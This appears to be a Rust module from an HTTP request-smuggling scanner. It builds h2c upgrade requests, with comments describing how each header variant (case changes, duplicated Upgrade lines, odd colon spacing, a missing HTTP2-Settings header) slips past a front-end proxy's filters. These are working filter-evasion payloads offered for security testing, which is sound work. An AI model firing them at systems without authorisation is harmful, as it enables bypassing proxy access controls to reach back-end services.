use super::{PayloadTier, format_cookies, format_custom_headers};

/// Value of the `HTTP2-Settings` header: the SETTINGS payload
/// MAX_CONCURRENT_STREAMS=100, INITIAL_WINDOW_SIZE=2^30, ENABLE_PUSH=0 as
/// base64url. [`crate::h2c`] repeats these settings in its SETTINGS frame.
const HTTP2_SETTINGS: &str = "AAMAAABkAARAAAAAAAIAAAAA";

/// Upgrade requests that differ in how a front-end treats them. Spelling
/// variations that every parser folds together (letter case or order of the
/// `Connection` tokens, spaces after a colon, other SETTINGS values) are left out.
const CORE_VARIANTS: [&str; 6] = [
    // As RFC 7540 §3.2 has it. Reaches the back-end through a front-end that
    // forwards all headers, hop-by-hop ones included.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: {settings}\r\n",
    // A front-end that drops every header named in `Connection`, then restores
    // `Upgrade` itself, only passes HTTP2-Settings on when it is not named.
    "Connection: Upgrade\r\nUpgrade: h2c\r\nHTTP2-Settings: {settings}\r\n",
    // No HTTP2-Settings at all: passes a filter that looks for it, and lenient
    // back-ends accept the upgrade without it.
    "Connection: Upgrade\r\nUpgrade: h2c\r\n",
    // Passes a filter that matches the header name in its usual spelling only.
    "Connection: Upgrade, http2-settings\r\nUpgrade: h2c\r\nhttp2-settings: {settings}\r\n",
    // Passes a filter that compares the protocol name case-sensitively.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade: H2C\r\nHTTP2-Settings: {settings}\r\n",
    // Passes an allowlist that only looks for `websocket`, and a filter for
    // exactly `h2c`. The back-end picks the protocol it knows from the list.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade: websocket, h2c\r\nHTTP2-Settings: {settings}\r\n",
];

/// Less likely ways past a front-end, for `--thorough`.
const EXTRA_VARIANTS: [&str; 4] = [
    // The list as two header lines: a filter may inspect only one of them.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade: websocket\r\nUpgrade: h2c\r\nHTTP2-Settings: {settings}\r\n",
    // A front-end that does not recognize this as `Upgrade` neither filters nor
    // drops it.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade : h2c\r\nHTTP2-Settings: {settings}\r\n",
    // Passes a filter that expects a space after the colon.
    "Connection: Upgrade, HTTP2-Settings\r\nUpgrade:\th2c\r\nHTTP2-Settings: {settings}\r\n",
    // Not an upgrade for the front-end, unless it adds `Connection: upgrade` to
    // every request it forwards, as many WebSocket configurations do.
    "Upgrade: h2c\r\nHTTP2-Settings: {settings}\r\n",
];

/// Generate every h2c upgrade request. See [`get_h2c_payloads_for`].
pub fn get_h2c_payloads(
    path: &str,
    host: &str,
    method: &str,
    custom_headers: &[String],
    cookies: &[String],
) -> Vec<String> {
    get_h2c_payloads_for(
        PayloadTier::Full,
        path,
        host,
        method,
        custom_headers,
        cookies,
    )
}

/// Generate the HTTP/1.1 requests that ask for an upgrade to cleartext HTTP/2.
///
/// Each is complete and unambiguously framed; [`crate::h2c`] judges them by the
/// HTTP/2 connection behind a `101` answer, not by timing.
/// Reference: <https://bishopfox.com/blog/h2c-smuggling-request>
pub fn get_h2c_payloads_for(
    tier: PayloadTier,
    path: &str,
    host: &str,
    method: &str,
    custom_headers: &[String],
    cookies: &[String],
) -> Vec<String> {
    let custom_header_str = format_custom_headers(custom_headers);
    let cookie_str = format_cookies(cookies);
    let extra: &[&str] = match tier {
        PayloadTier::Core => &[],
        PayloadTier::Full => &EXTRA_VARIANTS,
    };

    CORE_VARIANTS
        .iter()
        .chain(extra)
        .map(|variant| {
            let upgrade = variant.replace("{settings}", HTTP2_SETTINGS);
            format!(
                "{method} {path} HTTP/1.1\r\n\
                 Host: {host}\r\n\
                 {custom_header_str}\
                 {cookie_str}\
                 {upgrade}\
                 Content-Length: 0\r\n\r\n"
            )
        })
        .collect()
}
